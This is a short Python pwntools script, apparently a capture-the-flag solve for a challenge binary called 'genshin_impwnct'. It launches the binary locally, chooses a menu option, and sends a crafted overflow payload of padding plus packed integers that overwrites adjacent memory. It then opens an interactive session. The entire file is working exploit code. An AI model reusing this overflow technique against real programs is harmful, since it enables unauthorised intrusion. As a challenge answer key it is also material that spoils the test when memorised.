import os
_HERE = os.path.dirname(os.path.abspath(__file__))
_CHALL = os.path.dirname(_HERE)
os.chdir(_CHALL)
_BIN = os.path.join(_CHALL, 'dist', 'genshin_impwnct')

from pwn import *

p = process(_BIN)

p.sendline(b"2")

p.send(b"A" * 36 + p32(0xa) + b"AAAAAAAA" + p32(0x41))

p.interactive()
